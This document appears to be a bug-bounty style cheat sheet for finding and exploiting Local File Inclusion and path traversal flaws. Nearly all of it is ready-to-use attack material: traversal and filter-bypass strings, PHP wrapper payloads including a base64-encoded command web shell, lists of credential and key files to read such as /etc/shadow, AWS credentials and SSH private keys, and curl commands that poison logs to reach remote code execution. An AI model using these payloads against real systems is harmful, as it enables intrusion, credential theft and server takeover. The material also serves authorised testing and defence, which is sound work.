# Hunt: Local File Inclusion (LFI) & Path Traversal

## Entry Points

| Parameter Pattern | Example |
|------------------|---------|
| `page=` | `?page=about` |
| `file=` | `?file=report.pdf` |
| `template=` | `?template=main` |
| `lang=` | `?lang=en` |
| `include=` | `?include=header` |
| `path=` | `?path=/home` |
| `dir=` | `?dir=uploads` |
| `document=` | `?document=invoice` |
| `folder=` | `?folder=assets` |
| `root=` | `?root=content` |
| `load=` | `?load=widget` |
| `read=` | `?read=config` |
| `show=` | `?show=article` |

## Basic Path Traversal

```
# Linux
../../../../etc/passwd
../../../etc/passwd
../../../../../../etc/passwd

# Windows
..\..\..\windows\win.ini
..\..\..\..\windows\system32\drivers\etc\hosts

# URL-encoded
..%2F..%2F..%2Fetc%2Fpasswd
..%252F..%252F..%252Fetc%252Fpasswd  (double encoding)
```

## Filter Bypass Techniques

### Null Byte (PHP < 5.3.4)
```
../../../../etc/passwd%00
../../../../etc/passwd%00.jpg
```

### Double Encoding
```
..%252F..%252F..%252Fetc%252Fpasswd
```

### Path Truncation (PHP < 5.3)
```
../../../../etc/passwd...................  (many dots)
```

### Stripped "../" Bypass
```
....//....//....//etc/passwd
..././..././..././etc/passwd
..%2f..%2f..%2fetc/passwd
```

### Absolute Path (if traversal stripped but root accepted)
```
/etc/passwd
/proc/self/environ
```

### PHP Wrapper Bypass
```
php://filter/convert.base64-encode/resource=index.php
php://filter/read=string.rot13/resource=index.php
php://input (POST body gets included)
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+ (requires allow_url_include)
```

## High-Value Target Files

### Linux
```bash
# User info
/etc/passwd
/etc/shadow

# System info
/etc/hostname
/etc/hosts
/etc/os-release
/proc/version
/proc/self/cmdline
/proc/self/environ
/proc/self/status
/proc/self/net/tcp
/proc/net/fib_trie

# Web app secrets
/var/www/html/.env
/var/www/html/config.php
/var/www/html/wp-config.php
/var/www/html/configuration.php  (Joomla)
/var/www/html/settings.php       (Drupal)
/opt/app/config/database.yml

# Cloud credentials
~/.aws/credentials
~/.aws/config
/home/ubuntu/.aws/credentials
/root/.aws/credentials

# SSH keys
~/.ssh/id_rsa
~/.ssh/authorized_keys
/root/.ssh/id_rsa
/etc/ssh/ssh_host_rsa_key

# App logs (useful for log poisoning)
/var/log/apache2/access.log
/var/log/nginx/access.log
/var/log/auth.log
/proc/self/fd/0  (stdin)

# Interesting system files
/etc/crontab
/var/spool/cron/crontabs/root
```

### Windows
```
C:\Windows\win.ini
C:\Windows\system.ini
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\xampp\htdocs\config.php
C:\Users\Administrator\.ssh\id_rsa
C:\Users\Administrator\AppData\Roaming\FileZilla\recentservers.xml
```

## LFI to RCE

### Log Poisoning
```bash
# 1. Inject PHP into User-Agent
curl -s http://target.com/ -H "User-Agent: <?php system(\$_GET['cmd']); ?>"

# 2. Access the LFI to trigger log
?file=../../../../var/log/apache2/access.log&cmd=id
```

### /proc/self/environ Poisoning
```bash
# Inject into User-Agent
curl http://target.com/ -H "User-Agent: <?php system(\$_GET['cmd']); ?>"

# Trigger
?file=../../../../proc/self/environ&cmd=id
```

### PHP Session File Inclusion
```bash
# 1. Set session value to PHP code
# (via login form, cookie manipulation, etc.)
# PHPSESSID is in /var/lib/php/sessions/sess_PHPSESSID

?file=../../../../var/lib/php/sessions/sess_YOUR_SESSION_ID
```

### phpinfo() File Disclosure + Race Condition Upload
Complex — use if phpinfo() is exposed, can upload a file.

### PHP Wrapper: Remote Code Execution
```
# If allow_url_include = On
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+&cmd=id

# Base64 decodes to: <?php system($_GET['cmd']); ?>
```

## Directory Listing / Path Disclosure

```bash
# Try accessing directories without index
http://target.com/uploads/
http://target.com/backups/
http://target.com/logs/

# Error messages may disclose full paths:
?file=../../../../etc/NONEXISTENT_FILE
```

## Automated Testing

```bash
# ffuf for path traversal wordlist
ffuf -u "http://target.com/page?file=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -fs 0

# or with dotdotpwn
dotdotpwn -m http -h target.com -f /etc/passwd -d 6
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Read /etc/passwd | Medium-High |
| Read app source code / .env / config | High |
| Read SSH private keys | Critical |
| Read AWS credentials | Critical |
| LFI → RCE via log poisoning | Critical |
| Path traversal in file download | High |
